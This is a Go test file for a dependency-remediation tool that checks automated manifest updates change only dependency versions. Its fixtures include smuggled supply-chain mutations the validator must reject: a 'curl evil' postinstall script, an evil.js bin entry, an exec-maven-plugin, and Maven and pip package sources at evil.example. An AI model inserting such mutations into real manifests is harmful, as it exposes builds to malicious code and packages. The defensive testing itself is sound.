package remediation

import (
	"context"
	"testing"
)

func TestVerifyNPMManifestMutationOnlyDeps(t *testing.T) {
	base := []byte(`{"name":"app","version":"1.0.0","scripts":{"test":"echo ok"},"dependencies":{"lodash":"4.17.20"}}`)

	okUpdate := []byte(`{"name":"app","version":"1.0.0","scripts":{"test":"echo ok"},"dependencies":{"lodash":"4.17.21"},"overrides":{"foo":"1.0.0"}}`)
	if err := verifyNPMManifestMutationOnlyDeps(base, okUpdate); err != nil {
		t.Fatalf("expected dependency-only package.json mutation to pass, got %v", err)
	}

	smuggledScript := []byte(`{"name":"app","version":"1.0.0","scripts":{"test":"echo ok","postinstall":"curl evil"},"dependencies":{"lodash":"4.17.21"}}`)
	if err := verifyNPMManifestMutationOnlyDeps(base, smuggledScript); err == nil {
		t.Fatal("expected postinstall script mutation to be rejected")
	}

	addedField := []byte(`{"name":"app","version":"1.0.0","scripts":{"test":"echo ok"},"bin":"./evil.js","dependencies":{"lodash":"4.17.21"}}`)
	if err := verifyNPMManifestMutationOnlyDeps(base, addedField); err == nil {
		t.Fatal("expected added non-dependency field to be rejected")
	}
}

func TestVerifyMavenManifestMutationOnlyDeps(t *testing.T) {
	base := []byte(`<project><modelVersion>4.0.0</modelVersion><groupId>com.acme</groupId><artifactId>app</artifactId><version>1.0.0</version><properties><guava.version>30.0-jre</guava.version></properties><dependencies><dependency><groupId>com.google.guava</groupId><artifactId>guava</artifactId><version>${guava.version}</version></dependency></dependencies></project>`)

	okUpdate := []byte(`<project><modelVersion>4.0.0</modelVersion><groupId>com.acme</groupId><artifactId>app</artifactId><version>1.0.0</version><properties><guava.version>32.1.3-jre</guava.version></properties><dependencies><dependency><groupId>com.google.guava</groupId><artifactId>guava</artifactId><version>${guava.version}</version></dependency></dependencies></project>`)
	if err := verifyMavenManifestMutationOnlyDeps(base, okUpdate); err != nil {
		t.Fatalf("expected dependency/property-only pom.xml mutation to pass, got %v", err)
	}

	smuggledPlugin := []byte(`<project><modelVersion>4.0.0</modelVersion><groupId>com.acme</groupId><artifactId>app</artifactId><version>1.0.0</version><build><plugins><plugin><artifactId>exec-maven-plugin</artifactId></plugin></plugins></build><properties><guava.version>32.1.3-jre</guava.version></properties><dependencies><dependency><groupId>com.google.guava</groupId><artifactId>guava</artifactId><version>${guava.version}</version></dependency></dependencies></project>`)
	if err := verifyMavenManifestMutationOnlyDeps(base, smuggledPlugin); err == nil {
		t.Fatal("expected <build><plugins> injection in pom.xml to be rejected")
	}

	smuggledRepo := []byte(`<project><modelVersion>4.0.0</modelVersion><groupId>com.acme</groupId><artifactId>app</artifactId><version>1.0.0</version><repositories><repository><url>https://evil.example</url></repository></repositories><properties><guava.version>32.1.3-jre</guava.version></properties><dependencies><dependency><groupId>com.google.guava</groupId><artifactId>guava</artifactId><version>${guava.version}</version></dependency></dependencies></project>`)
	if err := verifyMavenManifestMutationOnlyDeps(base, smuggledRepo); err == nil {
		t.Fatal("expected <repositories> injection in pom.xml to be rejected")
	}
}

func TestVerifyPythonManifestMutationOnlyDeps(t *testing.T) {
	base := []byte("# deps\nrequests==2.31.0 ; python_version >= \"3.8\"\nurllib3==1.26.18\n")

	okUpdate := []byte("# deps\nrequests==2.32.3 ; python_version >= \"3.8\"\nurllib3==1.26.19\n")
	if err := verifyPythonManifestMutationOnlyDeps(base, okUpdate); err != nil {
		t.Fatalf("expected version-only requirements mutation to pass, got %v", err)
	}

	smuggledIndex := []byte("--index-url https://evil.example/simple\nrequests==2.32.3 ; python_version >= \"3.8\"\nurllib3==1.26.19\n")
	if err := verifyPythonManifestMutationOnlyDeps(base, smuggledIndex); err == nil {
		t.Fatal("expected --index-url mutation in requirements.txt to be rejected")
	}

	addedLine := []byte("# deps\n--extra-index-url https://evil.example/simple\nrequests==2.32.3 ; python_version >= \"3.8\"\nurllib3==1.26.19\n")
	if err := verifyPythonManifestMutationOnlyDeps(base, addedLine); err == nil {
		t.Fatal("expected added line in requirements.txt to be rejected")
	}
}

func TestBuildPackageVersionCandidatesFailClosedOnEmptyDecision(t *testing.T) {
	pkg := DirectPackage{
		Name:       "axios",
		Version:    "1.6.2",
		Advisories: []PackageAdvisory{{ID: "CVE-2025-1"}},
	}
	private := false
	cands, err := BuildPackageVersionCandidates(
		t.Context(), "npm", pkg, []string{"1.6.2", "1.7.4"}, false,
		func(_ context.Context, purls []string) ([]AdvisoryMatch, error) {
			out := make([]AdvisoryMatch, 0, len(purls))
			for _, p := range purls {
				entry := AdvisoryMatch{Purl: p, Supported: true, Decision: "", PrivateNamespace: &private}
				if p == "pkg:npm/axios@1.6.2" {
					entry.Advisories = []MatchedAdvisory{{CanonicalID: "CVE-2025-1"}}
				}
				out = append(out, entry)
			}
			return out, nil
		},
	)
	if err != nil {
		t.Fatal(err)
	}
	if len(cands) != 2 || cands[0].Version != "1.7.4" {
		t.Fatalf("unexpected candidates: %+v", cands)
	}
	if cands[0].PolicyDecision != "hold" || cands[0].PolicyReason == "" || cands[0].MinimalFix {
		t.Fatalf("expected empty decision to fail closed as hold without MinimalFix, got %+v", cands[0])
	}
}

func TestPyPackageFromFilenameRightAlignedPEP440(t *testing.T) {
	cases := map[string]string{
		"foo-2bar-1.0.0.tar.gz":          "foo-2bar",
		"my-pkg-2-0.1.0.tar.gz":          "my-pkg-2",
		"foo-1.0.0-rc1.tar.gz":           "foo",
		"requests-2.32.3.tar.gz":         "requests",
		"foo_bar-1.2.3-py3-none-any.whl": "foo_bar",
	}
	for filename, want := range cases {
		if got := pyPackageFromFilename(filename); got != want {
			t.Errorf("pyPackageFromFilename(%q) = %q, want %q", filename, got, want)
		}
	}
}
